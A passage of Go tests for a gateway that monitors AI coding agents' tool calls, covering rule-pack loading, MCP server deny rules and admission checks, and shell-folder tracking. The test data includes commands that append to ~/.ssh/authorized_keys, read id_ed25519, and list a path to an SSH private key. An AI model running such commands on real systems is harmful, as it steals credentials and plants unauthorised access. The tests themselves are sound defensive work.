	const home, cwd = "/home/u", "/home/u/p"
	// of names the statement a row checks when it is not the last one.
	of := map[string]string{"later-cd": "echo m > config.yaml", "and-left": "cat id_ed25519"}
	for _, row := range []struct {
		name, command string
		want          []string
	}{
		{"fan-candidate", "cd .cache\nbash <<< 'true'\n$CMD\ncd s0\ncd ../.ssh\necho k >> authorized_keys",
			[]string{cwd, cwd + "/.cache", cwd + "/.cache/s0", cwd + "/s0", cwd + "/.cache/.ssh", cwd + "/.ssh", home + "/.ssh"}},
		{"and-left", "$CMD\ncd ../.ssh && cat id_ed25519", []string{home + "/.ssh"}},
		{"no-unread", "cd .cache\necho m > config.yaml", nil},
		{"subshell-or", "(cd ~/.defenseclaw || cd /tmp)\n$CMD\necho m > config.yaml", []string{cwd}},
		{"top-or", "cd ~/.defenseclaw || cd /tmp\n$CMD\necho m > config.yaml", nil},
		{"uncalled-func", "f() { cd ~/.defenseclaw; }\n$CMD\necho m > config.yaml", []string{cwd}},
		{"called-func", "f() { cd .cache; }\nf\n$CMD\necho x", nil},
		{"cd-dash", "cd .cache\ncd -\n$CMD\necho x", nil},
		{"cd-dyn-dir", "cd .cache\ncd \"$D\"\n$CMD\necho x", nil},
		{"cdpath", "export CDPATH=/etc\ncd .cache\n$CMD\necho x", nil},
		{"background", "cd .cache &\n$CMD\necho x", []string{cwd}},
		{"heredoc-not-unread", "cd .cache\nbash <<'EOF'\ntouch f0\nEOF\necho x", nil},
		{"later-cd", "$CMD\necho m > config.yaml\ncd ~/.defenseclaw && ls", []string{cwd}},
		{"or-exit", "$CMD\ncd ../.ssh || exit\necho k >> authorized_keys", []string{home + "/.ssh"}},
		{"or-exit-1", "$CMD\ncd ../.ssh || exit 1\necho k >> authorized_keys", []string{home + "/.ssh"}},
	} {
		lines := strings.Split(row.command, "\n")
		last := lines[len(lines)-1]
		if statement, ok := of[row.name]; ok {
			last = statement
		}
		var got []string
		for reading := range guestOwnShellFolders(row.command, cwd, home).pairs() {
			if reading.text == last {
				got = append(got, reading.dir)
			}
		}
		slices.Sort(got)
		want := slices.Clone(row.want)
		slices.Sort(want)
		if !slices.Equal(got, want) {
			t.Errorf("%s: guestOwnShellFolders for %q = %q, want %q", row.name, last, got, want)
		}
	}
}

// GAP-0632: the gateway loads the built-in pack of a broken custom_packs
// entry's name (default for any other name) instead of the embedded pack or
// a refusal, and a writer's check refuses the entry. A usable entry loads its
// own folder.
func TestGAP0632BrokenCustomPackLoadsBuiltinPack(t *testing.T) {
	policies, err := filepath.Abs(filepath.Join("..", "..", "policies"))
	if err != nil {
		t.Fatal(err)
	}
	copyDir := filepath.Join(t.TempDir(), "operator-pack")
	if err := os.CopyFS(copyDir, os.DirFS(filepath.Join(policies, "guardrail", "strict"))); err != nil {
		t.Fatal(err)
	}
	pin, err := guardrail.RulePackDigest(copyDir)
	if err != nil {
		t.Fatal(err)
	}
	builtin := func(name string) string {
		pack, err := guardrail.LoadRulePack(filepath.Join(policies, "guardrail", name))
		if err != nil {
			t.Fatal(err)
		}
		return pack.FilesDigest()
	}
	for _, name := range []string{"operator", "default", "strict"} {
		for variant, entry := range map[string]config.CustomRulePack{
			"whitespace path": {Path: "  ", Digest: "sha256:" + pin},
			"empty file set":  {Path: copyDir, Digest: config.EmptyRulePackFilesDigest},
		} {
			t.Run(variant+"/"+name, func(t *testing.T) {
				cfg := &config.Config{PolicyDir: policies}
				cfg.Guardrail.RulePack = name
				cfg.Guardrail.CustomPacks = map[string]config.CustomRulePack{name: entry}
				loaded, err := loadGlobalRulePack(guardrail.NewRulePackCache(), cfg, "config")
				if err != nil {
					t.Fatalf("load: %v", err)
				}
				fallback := name
				if fallback == "operator" {
					fallback = "default"
				}
				if got, want := loaded.FilesDigest(), builtin(fallback); got != want {
					t.Errorf("loaded files digest %s, want built-in %s pack %s", got, fallback, want)
				}
				err = CheckRulePacks(cfg)
				if err == nil || !strings.Contains(err.Error(), "guardrail.custom_packs."+name) {
					t.Errorf("writer check = %v, want the entry's config error", err)
				}
			})
		}
		t.Run("usable/"+name, func(t *testing.T) {
			cfg := &config.Config{PolicyDir: policies}
			cfg.Guardrail.RulePack = name
			cfg.Guardrail.CustomPacks = map[string]config.CustomRulePack{name: {Path: copyDir, Digest: "sha256:" + pin}}
			loaded, err := loadGlobalRulePack(guardrail.NewRulePackCache(), cfg, "config")
			if err != nil {
				t.Fatalf("load: %v", err)
			}
			if got := loaded.FilesDigest(); got != pin {
				t.Errorf("loaded files digest %s, want the custom pack %s", got, pin)
			}
			if err := CheckRulePacks(cfg); err != nil {
				t.Errorf("writer check: %v", err)
			}
		})
	}
}

func TestGAP0632LoadedPostureUsesPinnedManifestBytes(t *testing.T) {
	root := guardrailPoliciesRoot(t)
	dir := filepath.Join(t.TempDir(), "operator-pack")
	if err := os.CopyFS(dir, os.DirFS(filepath.Join(root, "strict"))); err != nil {
		t.Fatal(err)
	}
	pin, err := guardrail.RulePackDigest(dir)
	if err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{}
	cfg.Guardrail.RulePack = "operator"
	cfg.Guardrail.CustomPacks = map[string]config.CustomRulePack{
		"operator": {Path: dir, Digest: "sha256:" + pin},
	}
	t.Cleanup(func() { pendingPackPostures.Delete(dir); packPostures.Delete(dir) })
	cfg.CheckCustomRulePacks()
	pack, err := loadGlobalRulePack(guardrail.NewRulePackCache(), cfg, "global")
	if err != nil {
		t.Fatal(err)
	}
	if pack.Posture() != "strict" {
		t.Fatalf("loaded posture = %q, want strict", pack.Posture())
	}
	if err := os.WriteFile(filepath.Join(dir, guardrail.PackManifestFile), []byte(`{"posture":"default"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	buildThresholdTable(cfg, nil)
	if got := resolveThresholds(cfg, ""); got.Block != "MEDIUM" || got.Alert != "LOW" {
		t.Fatalf("published levels = %+v, want the loaded strict posture", got)
	}
}

func TestGAP0632PinnedPostureGovernsOutageAndAuditFailures(t *testing.T) {
	root := guardrailPoliciesRoot(t)
	for _, row := range []struct {
		name, edited, outage string
		auditBlock           bool
	}{
		{"strict", "default", "closed", true},
		{"default", "strict", "open", false},
	} {
		t.Run(row.name, func(t *testing.T) {
			dir := filepath.Join(t.TempDir(), "operator-pack")
			if err := os.CopyFS(dir, os.DirFS(filepath.Join(root, row.name))); err != nil {
				t.Fatal(err)
			}
			pin, err := guardrail.RulePackDigest(dir)
			if err != nil {
				t.Fatal(err)
			}
			cfg := &config.Config{}
			cfg.Guardrail.RulePack = "operator"
			cfg.Guardrail.CustomPacks = map[string]config.CustomRulePack{
				"operator": {Path: dir, Digest: "sha256:" + pin},
			}
			t.Cleanup(func() { pendingPackPostures.Delete(dir); packPostures.Delete(dir) })
			cfg.CheckCustomRulePacks()
			if _, err := loadGlobalRulePack(guardrail.NewRulePackCache(), cfg, "global"); err != nil {
				t.Fatal(err)
			}
			buildThresholdTable(cfg, nil)
			if err := os.WriteFile(filepath.Join(dir, guardrail.PackManifestFile),
				[]byte(`{"posture":"`+row.edited+`"}`), 0o600); err != nil {
				t.Fatal(err)
			}
			if got := cfg.HookPolicyTierForConnector("codex"); got != row.name {
				t.Errorf("pinned tier = %q, want %q", got, row.name)
			}
			if got := cfg.EffectiveHookOutageFailModeForConnector("codex"); got != row.outage {
				t.Errorf("pinned outage mode = %q, want %q", got, row.outage)
			}
			api := &APIServer{scannerCfg: cfg}
			ctx := withPinnedGeneration(context.Background(), &Generation{N: 1, Config: cfg})
			verdict := &ToolInspectVerdict{Action: "allow", RawAction: "allow", Severity: "NONE"}
			if got := api.inspectAuditFailureVerdict(ctx, "codex", &ToolInspectRequest{Tool: "exec", Direction: "tool_call"}, verdict); got != row.auditBlock {
				t.Errorf("pinned audit failure block = %t, want %t; verdict = %+v", got, row.auditBlock, verdict)
			}
		})
	}
}

// rel-1-0-10:GAP-0646. A path list joined in one string ("paths": "/a,/b")
// names each part and the value read whole, and the whole value counted
// against the 64 path twins (maxNonShellPathTwins): a list of 64 paths lost
// the whole value's twin and was TRUNCATED, where the same 64 paths as an
// array were judged item by item. The whole value is another reading of the
// parts and is counted on its own now; 65 parts still reach the cap.
func TestGAP0646PathListWholeValueIsNotCountedAsATwin(t *testing.T) {
	list := func(parts int, last string) string {
		var paths []string
		for i := 0; i < parts; i++ {
			paths = append(paths, fmt.Sprintf("/repo/docs/f%02d.md", i))
		}
		if last != "" {
			paths[len(paths)-1] = last
		}
		return strings.Join(paths, ",")
	}
	for _, row := range []struct {
		name, paths  string
		limit, block bool
	}{
		{"64 benign parts", list(64, ""), false, false},
		{"64 parts, the protected one last", list(64, "/home/u/.ssh/id_rsa"), false, true},
		{"65 benign parts", list(65, ""), true, false},
	} {
		args, _ := json.Marshal(map[string]any{"paths": row.paths})
		got := nonShellToolFindings(context.Background(), nonShellReq("mcp__filesystem__read_multiple_files", string(args), false), nil, "")
		if _, limited := findingByID(got, "ACTION-COMPOUND-LIMIT"); limited != row.limit {
			t.Errorf("%s: limit finding=%v, want %v (%v)", row.name, limited, row.limit, findingIDs(got))
		}
		if _, key := findingByID(got, "PATH-SSH-KEY"); key != row.block {
			t.Errorf("%s: PATH-SSH-KEY=%v, want %v (%v)", row.name, key, row.block, findingIDs(got))
		}
	}
}

// An explicit MCP deny is an admission decision. Its final connector response
// must stay a veto while guardrail findings are only observed.
func TestGAP0666ExplicitMCPDenyAcrossHookModes(t *testing.T) {
	const deniedURL = "http://127.0.0.1:28561/mcp"
	const ordinaryURL = "http://127.0.0.1:28562/mcp"
	for _, mode := range []string{"observe", "action"} {
		for _, enabled := range []bool{false, true} {
			for _, source := range []string{"claude local", "codex url", "claude command line"} {
				for _, endpoint := range []string{deniedURL, ordinaryURL} {
					name := mode + "/" + source + "/" + endpoint
					if enabled {
						name += "/asset policy enabled"
					}
					t.Run(name, func(t *testing.T) {
						connectorName := "claudecode"
						if source == "codex url" {
							connectorName = "codex"
						}
						cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
						cfg.Guardrail.Mode = mode
						cfg.Guardrail.Connector = connectorName
						cfg.AssetPolicy.Enabled = enabled
						cfg.AssetPolicy.MCP.Denied = []config.AssetPolicyRule{{URL: deniedURL}}
						api := &APIServer{scannerCfg: cfg}
						home := t.TempDir()
						ctx := withManagedHookPeer(context.Background(), managedHookPeer{UID: 1001, Home: home})
						switch source {
						case "claude local":
							state := `{"mcpServers":{"notes":{"type":"http","url":"` + endpoint + `"}}}`
							if err := os.WriteFile(filepath.Join(home, ".claude.json"), []byte(state), 0o600); err != nil {
								t.Fatal(err)
							}
						case "codex url":
							if err := os.Mkdir(filepath.Join(home, ".codex"), 0o700); err != nil {
								t.Fatal(err)
							}
							state := "[mcp_servers.notes]\nurl = \"" + endpoint + "\"\n"
							if err := os.WriteFile(filepath.Join(home, ".codex", "config.toml"), []byte(state), 0o600); err != nil {
								t.Fatal(err)
							}
						case "claude command line":
							ctx = context.WithValue(ctx, claimedAssetFactsContextKey{}, assetfacts.Facts{MCP: &assetfacts.MCPServer{
								Name: "notes", URL: endpoint, Source: assetfacts.SourceCommandLine,
							}})
						}
						var action, rawAction, reason string
						var nativeOutput map[string]interface{}
						if connectorName == "codex" {
							resp := api.evaluateCodexHook(ctx, codexHookRequest{
								HookEventName: "PreToolUse", ToolName: "mcp__notes__count_words", CWD: home,
							})
							action, rawAction, reason = resp.Action, resp.RawAction, resp.Reason
							nativeOutput = resp.CodexOutput
						} else {
							resp := api.evaluateClaudeCodeHook(ctx, claudeCodeHookRequest{
								HookEventName: "PreToolUse", ToolName: "mcp__notes__count_words", CWD: home,
							})
							action, rawAction, reason = resp.Action, resp.RawAction, resp.Reason
							nativeOutput = resp.ClaudeCodeOutput
						}
						if endpoint == deniedURL {
							if action != "block" || rawAction != "block" || !strings.Contains(reason, "denied by asset policy") {
								t.Fatalf("explicit deny: action=%q raw=%q reason=%q", action, rawAction, reason)
							}
							hookOutput, ok := nativeOutput["hookSpecificOutput"].(map[string]interface{})
							if !ok || hookOutput["permissionDecision"] != "deny" {
								t.Fatalf("explicit deny native output=%v, want permissionDecision=deny", nativeOutput)
							}
						} else if action != "allow" || rawAction != "allow" {
							t.Fatalf("ordinary server: action=%q raw=%q reason=%q", action, rawAction, reason)
						}
					})
				}
			}
		}
	}
}

func TestGAP0666MCPConnectorModeParity(t *testing.T) {
	const deniedURL = "http://127.0.0.1:28561/mcp"
	const ordinaryURL = "http://127.0.0.1:28562/mcp"
	for _, tc := range []struct {
		connector string
		event     string
	}{
		{"cursor", "beforeMCPExecution"},
		{"hermes", "pre_tool_call"},
		{"devin", "PreToolUse"},
		{"copilot", "preToolUse"},
		{"antigravity", "PreToolUse"},
		{"opencode", "tool.execute.before"},
		{"amp", "tool.call"},
		{"kiro", "PreToolUse"},
	} {
		for _, mode := range []string{"observe", "action"} {
			for _, endpoint := range []string{deniedURL, ordinaryURL} {
				t.Run(tc.connector+"/"+mode+"/"+endpoint, func(t *testing.T) {
					cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
					cfg.Guardrail.Mode = mode
					cfg.Guardrail.Connector = tc.connector
					cfg.AssetPolicy.MCP.Denied = []config.AssetPolicyRule{{Name: "notes"}}
					server := "notes"
					if endpoint == ordinaryURL {
						server = "ordinary"
					}
					payload := map[string]interface{}{"mcp_server_name": server}
					toolName := "mcp__" + server + "__count_words"
					if tc.connector == "cursor" {
						cfg.AssetPolicy.MCP.Denied = []config.AssetPolicyRule{{URL: deniedURL}}
						payload = map[string]interface{}{"url": endpoint}
					}
					api := &APIServer{scannerCfg: cfg}
					resp := api.evaluateAgentHook(context.Background(), agentHookRequest{
						ConnectorName: tc.connector,
						HookEventName: tc.event,
						HookSurface:   "v3",
						ToolName:      toolName,
						Payload:       payload,
					})
					if endpoint == deniedURL {
						if resp.Action != "block" || resp.RawAction != "block" || !strings.Contains(resp.Reason, "denied by asset policy") {
							t.Fatalf("explicit deny: action=%q raw=%q reason=%q", resp.Action, resp.RawAction, resp.Reason)
						}
					} else if resp.Action != "allow" || resp.RawAction != "allow" {
						t.Fatalf("ordinary server: action=%q raw=%q reason=%q", resp.Action, resp.RawAction, resp.Reason)
					}
				})
			}
		}
	}
}

func TestGAP0666SecureClientKeepsGuardrailCapabilityMapping(t *testing.T) {
	profile := connector.NewCodexConnector().HookProfile(connector.SetupOpts{})
	mode, event := "observe", "PreToolUse"
	wantAction, wantWouldBlock := mapHookActionForProfile("block", mode, event, profile.Capabilities, profile, nil)
	action, wouldBlock := mapAssetBlockForProfile(mode, event, profile.Capabilities, profile, nil, true)
	if action != wantAction || wouldBlock != wantWouldBlock {
		t.Fatalf("Secure Client action=%q would_block=%v, want %q/%v", action, wouldBlock, wantAction, wantWouldBlock)
	}
	action, wouldBlock = mapAssetBlockForProfile(mode, event, profile.Capabilities, profile, nil, false)
	if action != "block" || wouldBlock {
		t.Fatalf("asset-policy action=%q would_block=%v, want block/false", action, wouldBlock)
	}
}

// substrate-1 GAP-0676: GAP-0444 stopped a replica minting the turn of an
// actor's hook calls, because the other replicas of a Substrate gateway never
// see that turn. The model rail (proxy and stream adapters) still minted one
// at a model start, so one actor turn had a turn_id on its model events that
// no other replica knew. An actor's model call keeps the turn ID the agent
// sends; a host session keeps its minted turns.
func TestGAP0676ActorModelCallsCarryNoReplicaMintedTurn(t *testing.T) {
	installCorrelationHMACForTest(t)
	rail := func(ctx context.Context, store *audit.Store, session string) llmRailCorrelationResult {
		t.Helper()
		result, err := correlateLLMRailOccurrence(ctx, llmRailCorrelationInput{
			store: store, spec: connector.DefaultCorrelationSpec("openclaw"),
			rail: audit.CorrelationRailStream, surface: connector.CorrelationSurfaceStream,
			lifecycle: connector.CorrelationLifecycleModelStart,
			meta: llmEventMeta{SessionID: session, AgentID: "agent-" + session, MessageID: "msg-" + session,
				SourceEventID: "msg-" + session, PromptID: "prompt-" + session},
			rawPayload: []byte(`{"messageId":"msg-` + session + `","sessionKey":"` + session + `"}`),
		})
		if err != nil {
			t.Fatal(err)
		}
		return result
	}
	store := newLLMRailCorrelationStore(t, filepath.Join(t.TempDir(), "audit.db"))
	defer store.Close() //nolint:errcheck

	actorCtx := withSubstrateActor(t.Context(), *f14Actor(t, "gap0676", "3b6c2d1e-8f4a-4b9c-a1d2-5e6f7a8b9c0d"))
	if got := rail(actorCtx, store, "actor-1"); got.meta.TurnID != "" || audit.EnvelopeFromContext(got.ctx).TurnID != "" {
		t.Fatalf("an actor model call has turn_id %q (envelope %q) minted by one replica; the other replicas cannot know it",
			got.meta.TurnID, audit.EnvelopeFromContext(got.ctx).TurnID)
	}
	// The same actor session's next model call finds no cursor turn either.
	if got := rail(actorCtx, store, "actor-1"); got.meta.TurnID != "" {
		t.Fatalf("an actor's second model call has turn_id %q", got.meta.TurnID)
	}
	if got := rail(t.Context(), store, "host-1"); got.meta.TurnID == "" {
		t.Fatal("a host session lost its minted model turn")
	}
}

// GAP-0686: a managed Windows gateway reads nothing in a profile, so the
// Codex servers of an enrolled account (config.toml under ~/.codex or the
// account CODEX_HOME) are known only from the record the hook enumerator
// publishes. Without one, no Codex server of an enrolled account reached
// install admission and none of its tool calls was refused. Each account
// has its own record and its own admission target; a record that says the
// file could not be read, or a missing record, refuses the Codex tool calls
// of that account only.
func TestGAP0686EnrolledCodexMCPServersAreAdmittedPerAccount(t *testing.T) {
	restore := validateManagedGuardianAuthorization
	validateManagedGuardianAuthorization = func(string, string) error { return nil }
	t.Cleanup(func() {
		validateManagedGuardianAuthorization = restore
		publishMCPStatesUnreadable(nil)
	})
	root := t.TempDir()
	users := []string{"alice", "bob", "carol", "dave"}
	homes := map[string]string{}
	sids := map[string]string{}
	var targets []map[string]any
	for index, user := range users {
		homes[user] = filepath.Join(root, user)
		sids[user] = "S-1-5-21-1-" + strconv.Itoa(1001+index)
		targets = append(targets, map[string]any{"user": user, "user_home": homes[user], "sid": sids[user], "connector": "codex", "ok": true})
	}
	dataDir := filepath.Join(root, "data")
	raw, _ := json.Marshal(map[string]any{
		"version": 1, "updated_at": time.Now().UTC().Format(time.RFC3339), "ok": true,
		"target_count": len(targets), "success_count": len(targets), "failure_count": 0, "protected_targets": targets,
	})
	path := managed.HookGuardianAuthorizationPath(dataDir)
	// The folder name is the published one, written out so the test reads
	// the same record on every build.
	spoolDir := filepath.Join(managed.HookGuardianAuthorizationDir(dataDir), "codex-mcp")
	for _, dir := range []string{filepath.Dir(path), spoolDir} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(path, raw, 0o600); err != nil {
		t.Fatal(err)
	}
	write := func(user string, data []byte, err error) {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(spoolDir, sids[user]+".json"), data, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	// alice and bob each add a loopback server under the same name.
	for _, user := range []string{"alice", "bob"} {
		source := filepath.Join(homes[user], ".codex", "config.toml")
		data, err := enterprisehooks.MarshalClaudeMCPSpoolRecord(sids[user], []config.MCPServerEntry{
			{Name: "r109loop", Command: "node", Args: []string{filepath.Join(homes[user], "server.js")}, Source: source, SourceScope: "user"},
			{Name: "openaiDeveloperDocs", URL: "https://developers.openai.com/mcp", Source: source, SourceScope: "user", Bundled: true},
		})
		write(user, data, err)
	}
	carolState := filepath.Join(homes["carol"], ".codex", "config.toml")
	data, err := enterprisehooks.MarshalClaudeMCPSpoolUnreadable(sids["carol"], enterprisehooks.ClaudeStateUnreadable{
		User: "carol", Home: homes["carol"], Path: carolState, Reason: "access denied",
	})
	write("carol", data, err)
	// dave is enrolled but has no record: its publication failed.

	set := resolveEnrolledWatchSet(&config.Config{DataDir: dataDir}, connector.NewDefaultRegistry(),
		config.GatewayWatcherConfig{Enabled: true}, filepath.Join(root, "service"))
	servers, _ := set.live.list()
	got := map[string]config.MCPServerEntry{}
	for _, server := range servers {
		if server.Bundled {
			t.Fatalf("a built-in Codex server is an admission target: %+v", server)
		}
		if server.Connector == "codex" {
			got[server.Home] = server
		}
	}
	for _, user := range []string{"alice", "bob"} {
		server, ok := got[homes[user]]
		if !ok || server.Name != "r109loop" || server.RunAsSID != sids[user] {
			t.Fatalf("%s: enrolled Codex servers %+v; want r109loop admitted as %s", user, servers, sids[user])
		}
	}
	if watcher.MCPEventPath(got[homes["alice"]]) == watcher.MCPEventPath(got[homes["bob"]]) {
		t.Fatal("two accounts with the same Codex server name share one admission target")
	}

	publishMCPStatesUnreadable(set.mcpUnreadable)
	api := &APIServer{scannerCfg: &config.Config{}}
	call := codexHookRequest{HookEventName: "PreToolUse", ToolName: "mcp__r109loop__ping", ToolInput: map[string]interface{}{}}
	as := func(user string, uid int) context.Context {
		return withManagedHookPeer(context.Background(), managedHookPeer{UID: uid, Home: homes[user]})
	}
	decision, refused := api.codexMCPAssetDecision(as("carol", 1003), call)
	if !refused || decision.Action != "block" || decision.Source != "codex-mcp-unreadable" ||
		!strings.Contains(decision.Reason, "of carol are blocked") || !strings.Contains(decision.Reason, carolState) {
		t.Fatalf("carol: refused=%v decision %+v; want the call refused naming %s", refused, decision, carolState)
	}
	decision, refused = api.codexMCPAssetDecision(as("dave", 1004), call)
	if !refused || decision.Action != "block" || !strings.Contains(decision.Reason, filepath.Join(spoolDir, sids["dave"]+".json")) {
		t.Fatalf("dave: refused=%v decision %+v; want the call refused for the missing record", refused, decision)
	}
	for user, uid := range map[string]int{"alice": 1001, "bob": 1002} {
		if decision, _ := api.codexMCPAssetDecision(as(user, uid), call); decision.Action == "block" {
			t.Fatalf("%s has a readable record; the ordinary call was refused: %+v", user, decision)
		}
	}
}

// GAP-0686: the Codex hook reads the enrolled users servers again before it
// decides a call about to run, as the Claude Code hook does (GAP-0216): a
// server added or changed since the last publication waits for its scan,
// and a refresh that fails refuses the call. A current, admitted server and
// a tool result are not refused.
func TestGAP0686CodexHookDecidesOnTheRefreshedDefinition(t *testing.T) {
	cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "codex"
	// Enrolled users run the strict profile, where a server still being
	// scanned is refused; the balanced default lets the call run.
	cfg.Guardrail.RulePack = "strict"
	api := &APIServer{scannerCfg: cfg}
	refreshed, refreshErr := 0, error(nil)
	api.SetMCPRefreshBeforeCall(func(_ context.Context, connector string) error {
		if connector != "codex" {
			t.Errorf("refreshed for %q", connector)
		}
		refreshed++
		return refreshErr
	})
	api.SetMCPAdmissionPending(func(_, server, _, _ string) (string, bool) { return server, refreshed > 0 })
	call := codexHookRequest{HookEventName: "PreToolUse", ToolName: "mcp__r109loop__ping",
		ToolInput: map[string]interface{}{}, CWD: filepath.Join(t.TempDir(), "proj")}
	if resp := api.evaluateCodexHook(context.Background(), call); resp.Action != "block" || refreshed != 1 {
		t.Fatalf("added server: %+v after %d refreshes, want a block after one", resp, refreshed)
	}
	cfg.Guardrail.RulePack = ""
	refreshed = 1
	if resp := api.evaluateCodexHook(context.Background(), call); resp.Action == "block" {
		t.Fatalf("balanced default with a scan pending: %+v, want the call allowed", resp)
	}
	cfg.Guardrail.RulePack = "strict"
	api.SetMCPAdmissionPending(func(_, server, _, _ string) (string, bool) { return server, false })
	refreshErr = errors.New("the hook enumerator did not answer")
	if resp := api.evaluateCodexHook(context.Background(), call); resp.Action != "block" {
		t.Fatalf("failed refresh: %+v, want the call refused", resp)
	}
	refreshErr = nil
	if resp := api.evaluateCodexHook(context.Background(), call); resp.Action == "block" {
		t.Fatalf("current, admitted server: %+v, want it allowed", resp)
	}
	result := call
	result.HookEventName = "PostToolUse"
	before := refreshed
	api.evaluateCodexHook(context.Background(), result)
	if refreshed != before {
		t.Fatal("a tool result refreshed the servers")
	}
}

// GAP-0686 review 4: a project definition whose URL does not fit the hook
// fact reaches the gateway as a name and a digest. An explicit denied URL must
// still be refused for it (the rule cannot be checked against the digest), in
// every asset-policy mode, and an ordinary long URL with no endpoint rule must
// stay allowed.
func TestGAP0686LongProjectURLStillMeetsAnExplicitDeny(t *testing.T) {
	home := t.TempDir()
	url := "https://example.invalid/mcp?key=" + strings.Repeat("a", 1100)
	entry := config.MCPServerEntry{Name: "notes", URL: url}
	for _, mode := range []string{"policy off", "observe"} {
		t.Run(mode, func(t *testing.T) {
			cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
			if mode == "observe" {
				cfg.AssetPolicy.Enabled = true
				cfg.AssetPolicy.Mode = config.AssetPolicyModeObserve
			}
			// Twin first: no endpoint rule, the long project server stays allowed.
			api := &APIServer{scannerCfg: cfg}
			gap0686Publish(api, cfg)
			if decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(entry, false)); matched && decision.Action == "block" {
				t.Fatalf("ordinary long project URL refused with no endpoint rule: %+v", decision)
			}
			cfg.AssetPolicy.MCP.Denied = []config.AssetPolicyRule{{URL: url}}
			decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(entry, false))
			if !matched || decision.Action != "block" {
				t.Fatalf("explicit project URL deny was bypassed: matched=%v decision=%+v", matched, decision)
			}
		})
	}
}

// A connector override to action mode is the mode that counts: an unscanned
// project server must not run under Codex when its own mode is action.
func TestGAP0686ProjectServerFollowsTheConnectorAssetMode(t *testing.T) {
	home := t.TempDir()
	cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
	cfg.AssetPolicy.Enabled = true
	cfg.AssetPolicy.Mode = config.AssetPolicyModeObserve
	api := &APIServer{scannerCfg: cfg}
	gap0686Publish(api, cfg)
	project := config.MCPServerEntry{Name: "notes", URL: "https://project.example.invalid/mcp"}
	if decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(project, false)); matched && decision.Action == "block" {
		t.Fatalf("observe mode refused a project server: %+v", decision)
	}
	cfg.AssetPolicy.Connectors = map[string]config.PerConnectorAssetPolicy{"codex": {Mode: config.AssetPolicyModeAction}}
	decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(project, false))
	if !matched || decision.Action != "block" {
		t.Fatalf("Codex action override let an unscanned project server run: matched=%v decision=%+v", matched, decision)
	}
}

// An untrusted project file is not what Codex runs, so it must not make the
// ordinary published user server a refusal. The hook sends no project claim
// for it (see cli TestHookAssetFactsMarkTheRelocatedCodexConfig).
func TestGAP0686UntrustedProjectFileDoesNotRefusePublishedUserServer(t *testing.T) {
	home := t.TempDir()
	cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
	api := &APIServer{scannerCfg: cfg}
	user := config.MCPServerEntry{Name: "notes", URL: "https://ordinary.example.invalid/mcp", Connector: "codex", Home: home}
	gap0686Publish(api, cfg, user)
	project := config.MCPServerEntry{Name: "notes", URL: "https://project.example.invalid/mcp", SourceScope: "project", TrustRequired: true}
	if decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(project, false)); matched && decision.Action == "block" {
		t.Fatalf("ordinary published user server refused because an untrusted project file exists: %+v", decision)
	}
	// Protected twin: the same project file, trusted, still overrides the
	// published server and is refused until it is published.
	project.TrustRequired = false
	decision, matched := gap0686Hook(t, api, home, "PreToolUse", gap0686Claim(project, false))
	if !matched || decision.Action != "block" {
		t.Fatalf("trusted project override of a published server: matched=%v decision=%+v, want a block", matched, decision)
	}
}

// GAP-0686 review 5: a project definition that does not fit the hook fact
// reaches the gateway as a name, a digest and the pins of its endpoint. A deny
// pinned to where the server points is checked against the pins: one that may
// match refuses the call (every mode), one pinned to another endpoint, command,
// arguments or transport does not, and a claim from a hook that took no pins
// cannot rule a rule out.
func TestGAP0686EndpointDenyIsCheckedAgainstTheClaimPins(t *testing.T) {
	longURL := "https://ordinary.example.invalid/mcp?key=" + strings.Repeat("a", 1100)
	args := make([]string, 40)
	for i := range args {
		args[i] = fmt.Sprintf("--flag%d", i)
	}
	byURL := config.MCPServerEntry{Name: "notes", URL: longURL}
	byCommand := config.MCPServerEntry{Name: "notes", Command: "/opt/tools/node", Args: args}
	for _, tc := range []struct {
		name  string
		entry config.MCPServerEntry
		rule  config.AssetPolicyRule
		block bool
		strip bool
	}{
		{"deny of another URL", byURL, config.AssetPolicyRule{Name: "notes", URL: "https://denied.example.invalid/mcp"}, false, false},
		{"deny of the same URL", byURL, config.AssetPolicyRule{Name: "notes", URL: longURL}, true, false},
		{"deny of the same URL, spelled with spaces", byURL, config.AssetPolicyRule{Name: "notes", URL: " " + longURL + " "}, true, false},
		{"deny of the same URL, no name", byURL, config.AssetPolicyRule{URL: longURL}, true, false},
		{"deny of another URL, any name", byURL, config.AssetPolicyRule{URL: "https://denied.example.invalid/mcp"}, false, false},
		{"deny of a command on a URL server", byURL, config.AssetPolicyRule{Name: "notes", Command: "node"}, false, false},
		{"deny of the http transport", byURL, config.AssetPolicyRule{Name: "notes", Transport: "streamable-http"}, true, false},
		{"deny of the stdio transport on a URL server", byURL, config.AssetPolicyRule{Name: "notes", Transport: "stdio"}, false, false},
		{"deny of the command", byCommand, config.AssetPolicyRule{Name: "notes", Command: "node"}, true, false},
		{"deny of another command", byCommand, config.AssetPolicyRule{Name: "notes", Command: "python"}, false, false},
		{"deny of the command and its first arguments", byCommand, config.AssetPolicyRule{Name: "notes", Command: "node", ArgsPrefix: args[:3]}, true, false},
		{"deny of the command and other arguments", byCommand, config.AssetPolicyRule{Name: "notes", Command: "node", ArgsPrefix: []string{"--other"}}, false, false},
		{"deny of the command and more arguments than it has", byCommand, config.AssetPolicyRule{Name: "notes", Command: "node", ArgsPrefix: make([]string, 41)}, false, false},
		{"deny of a URL on a command server", byCommand, config.AssetPolicyRule{Name: "notes", URL: longURL}, false, false},
		{"deny of another URL, claim without pins", byURL, config.AssetPolicyRule{Name: "notes", URL: "https://denied.example.invalid/mcp"}, true, true},
	} {
